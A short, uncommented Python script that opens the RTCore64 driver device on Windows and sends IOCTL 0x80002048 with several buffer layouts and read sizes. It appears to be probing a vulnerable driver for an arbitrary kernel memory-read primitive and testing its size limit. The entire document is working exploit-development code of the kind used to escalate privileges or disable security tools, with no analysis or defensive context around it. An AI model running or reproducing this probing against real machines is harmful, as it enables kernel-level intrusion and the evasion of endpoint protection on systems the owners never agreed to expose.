import ctypes, ctypes.wintypes as wt, struct
b = open("RTCore64_ab.sys", "rb").read()
print("size", len(b), "ioctl 80002048 at", b.find(b"\x48\x20\x00\x80"))
print("RTCore64 str at", b.find(b"RTCore64"))
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.CreateFileW.restype = wt.HANDLE
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
print("dev", h, "err", ctypes.get_last_error())
if h and h != wt.HANDLE(-1).value:
    def t(insz, outsz, rs, vo, size=4):
        buf = (ctypes.c_ubyte * 0x100000)()
        struct.pack_into("<Q", buf, 0x08, 0x1000)
        struct.pack_into("<I", buf, rs, size)
        out = wt.DWORD(0)
        ok = k32.DeviceIoControl(h, 0x80002048, buf, insz, buf, outsz, ctypes.byref(out), None)
        return ok, ctypes.get_last_error(), bytes(buf[vo:vo+16]).hex()
    for insz, outsz, rs, vo in ((48,48,0x18,0x1C),(40,40,0x18,0x1C),(48,48,0x10,0x18),
                                (48,0x1000,0x18,0x1C),(48,0x1000,0x10,0x18),(40,0x1000,0x18,0x1C)):
        ok, err, d = t(insz, outsz, rs, vo)
        print("in%#x out%#x rs@%#x ->" % (insz, outsz, rs), ok, err, d)
    print("--- ceiling ---")
    for sz in (4, 0x40, 0x100, 0x400, 0x1000, 0x10000):
        ok, err, d = t(48, 0x100000, 0x18, 0x1C, sz)
        print("read", sz, "->", ok, err, d)
